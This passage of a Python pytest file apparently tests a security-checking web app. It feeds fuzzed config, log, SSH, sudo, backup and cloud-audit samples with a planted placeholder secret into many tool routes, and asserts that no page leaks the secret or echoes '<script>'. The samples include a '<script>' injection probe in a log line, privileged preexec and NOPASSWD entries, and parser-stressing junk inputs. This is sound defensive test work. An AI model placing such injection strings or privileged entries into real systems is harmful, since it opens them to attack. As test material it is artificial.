    "/tools/https": ([https_tool.SAMPLE], "GET /a?token={SECRET} HTTP/1.1\nHost: a.example\nCookie: sid={SECRET}\n\nHTTP/1.1 301 X\nSet-Cookie: sid={SECRET}\nLocation: https://a.example/?token={SECRET}\n\nHTTP/1.1 200 OK\n".replace("{SECRET}", SECRET)),
    "/tools/cache": ([cache_tool.SAMPLE], "GET /me HTTP/1.1\nHost: a.example\nCookie: sid={SECRET}\nAuthorization: Bearer {SECRET}\n\nHTTP/1.1 200 OK\nCache-Control: public, max-age=60\nSet-Cookie: sid={SECRET}\nAge: 3\n".replace("{SECRET}", SECRET)),
    "/tools/cors": ([cors_tool.SAMPLE], "\nGET /api HTTP/1.1\nHost: a.example\nOrigin: https://b.example\nCookie: sid={SECRET}\nAuthorization: Bearer {SECRET}\n\nHTTP/1.1 200 OK\nAccess-Control-Allow-Origin: https://b.example\n".replace("{SECRET}", SECRET)),
    "/tools/cookie": ([cookie_tool.SAMPLE], "\nSet-Cookie: sid={SECRET}; Path=/\nSet-Cookie: role={SECRET}; Secure\n".replace("{SECRET}", SECRET)),
    "/tools/sbom": ([sbom_tool.sample()], f'\n{{"bomFormat": "CycloneDX", "specVersion": "1.6", "components": [{{"name": "a", "version": "1", "purl": "pkg:npm/a@1?download_url=http://kim:{SECRET}@a.example/a.tgz"}}]}}\n'),
    "/tools/passkey": ([passkey_tool.sample()], f'\n{{"challenge": "AAAA", "rpId": "https://kim:{SECRET}@a.example/", "allowCredentials": []}}\n'),
    "/tools/sigma": ([sigma_tool.SAMPLE], f"\n    extra:\n        CommandLine|contains: 'tool --password {SECRET} https://a:{SECRET}@b.example/'\n"),
    "/tools/process": ([process_tool.sample_process()], f"\n   999       1 kim                Mon Dec 14 09:12:03 2026  0.0 /opt/app --password {SECRET} --url https://a:{SECRET}@b.example/\n"),
    "/tools/router": ([router_tool.sample_router(), router_tool.GOOD], f"\nconfig wifi-iface\n    option ssid 'x'\n    option encryption 'psk2'\n    option key '{SECRET}'\n"),
    "/tools/windows": ([windows_tool.sample_windows()], f"\nHKEY_LOCAL_MACHINE\\SOFTWARE\n    AutoAdminLogon    REG_SZ    1\n    DefaultPassword    REG_SZ    {SECRET}\n\nMountPoint : C:\nProtectionStatus : Off\nRecoveryPassword : {SECRET}\n"),
    "/tools/nameserver": ([nameserver_tool.sample_nameserver(), "interface=" + "," * 4000 + "\nstop-dns-rebind\nlisten-address=::%%%,300.1.1.1\ntftp-root=\nenable-tftp", "interface=" + "*[" * 4000 + "\nno-hosts"], f"\n==> /etc/bind/a.conf <==\nkey k {{ algorithm hmac-sha256; secret \"{SECRET}\"; }};\n==> /etc/bind/db.x.example <==\n@ IN SOA a b 1 1 1 1 1\n@ IN TXT \"password={SECRET}\"\n"),
    "/tools/mailserver": ([mailserver_tool.sample_mailserver()], f"\nsmtp_sasl_password_maps = static:a:{SECRET}\npassdb {{\n  driver = static\n  args = password={SECRET} nopassword=yes\n}}\n"),
    "/tools/share": ([share_tool.sample_share()], f"\n[x]\nroot preexec = /srv/a --password={SECRET} smb://a:{SECRET}@db/x\nvaild users = --password={SECRET}\n"),
    "/tools/sudo": ([sudo_tool.sample_sudo()], f"\nkim ALL=(root) NOPASSWD: /srv/a --password={SECRET} postgres\\://a\\:{SECRET}@db/x\n"),
    "/tools/unit": ([unit_tool.sample_unit()], f"\n[Service]\nEnvironment=API_KEY={SECRET}\nExecStart=/srv/a --password={SECRET} postgres://a:{SECRET}@db/x\n"),
    "/tools/ssh": ([ssh_tool.sample_keys(), ssh_tool.SAMPLE_CONFIG], f"\n-----BEGIN OPENSSH PRIVATE KEY-----\n{SECRET}\n-----END OPENSSH PRIVATE KEY-----\ncommand=\"mysql -p{SECRET} x\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA a\nHost a\n  ProxyCommand tool --password {SECRET}\n"),
    "/tools/webroot": ([webroot_tool.sample_list()], "\n-rw-r--r-- 1 a a 5 Foo 99 2028 /var/www/html/a.php\n9999-99-99 99:99|2028-01-01 00:00|1|644|a|/x.php\n"),
    "/tools/backup": ([s[1] for s in backup_tool.SAMPLES.values()], f"\nmysqldump -u root -p{SECRET} shop > a.sql\nexport RESTIC_PASSWORD={SECRET}\npg_dump postgres://app:{SECRET}@db/app > b.sql\nmysqldump --password={SECRET} shop | gzip > c.gz\n"),
    "/tools/mcp": ([s[1]() for s in mcp_tool.SAMPLES.values()], f'\n{{"mcpServers": {{"a": {{"command": "npx", "args": ["b", "--api-key", "{SECRET}"], "env": {{"API_TOKEN": "{SECRET}"}}, "headers": {{"Authorization": "Bearer {SECRET}"}}}}}}}}\n'),
    "/tools/keys": ([key_tool.sample()], f"\nAPP_PASSWORD={SECRET}\nmysql://app:{SECRET}@db.example/app\n"),
    "/tools/sso": ([s[1] for s in sso_tool.SAMPLES.values()], f"\nhttps://a.example/cb?code={SECRET}&state={SECRET}&access_token={SECRET}\n"),
    "/tools/libs": ([libs_tool.SAMPLE], ""),
    "/logs/cloud": (["\n".join(json.dumps(row) for row in json.loads(cloud_log.sample_cloud_log())["Records"])],
                    "\n" + json.dumps({"eventTime": "2027-01-12T03:00:00Z", "eventName": "CreateLoginProfile", "eventSource": "iam.amazonaws.com", "userIdentity": {"type": "IAMUser", "userName": "kim", "accessKeyId": f"AKIA{SECRET}"},
                                       "requestParameters": {"userName": "lee", "password": SECRET}, "responseElements": {"credentials": {"sessionToken": SECRET}}, "userAgent": SECRET})),
    "/logs/file": ([log_check.sample_log()], f'\n203.0.113.90 - - [02/Mar/2026:09:01:00 +0900] "GET /x?token={SECRET}&q=<script> HTTP/1.1" 200 1 "-" "x"'),
    "/code": ([case_study2.CODE, case_study4.CONF], f'\nSECRET_KEY = "{SECRET}"\n'),
}


def broken(text, dice):
    for _ in range(dice.randint(1, 8)):
        at, end = dice.randrange(len(text) + 1), dice.randint(1, 20)
        text = dice.choice([text[:at] + dice.choice(JUNK) + text[at:], text[:at] + text[at + end:], text[:at] + text[at - end:at] + text[at:]])
    return text


@pytest.mark.parametrize("path", CASES)
def test_broken_samples(client, path):  # noqa: F811
    client.application.config["PROPAGATE_EXCEPTIONS"] = True
    dice, (samples, secret) = random.Random(7), CASES[path]
    for _ in range(60):
        page = send(client, path, **{"code" if path == "/code" else "text": broken(dice.choice(samples), dice) + secret})
        assert page.status_code == 200 and "<script>" not in page.text and SECRET not in page.text


def test_checked_code_does_not_print_warnings():
    run = subprocess.run([sys.executable, "-c", "from lab.code_check import check_code; check_code('x = \"\\\\i\"', lang='python')"], capture_output=True, text=True, encoding="utf-8")
    assert run.returncode == 0 and "SyntaxWarning" not in run.stderr
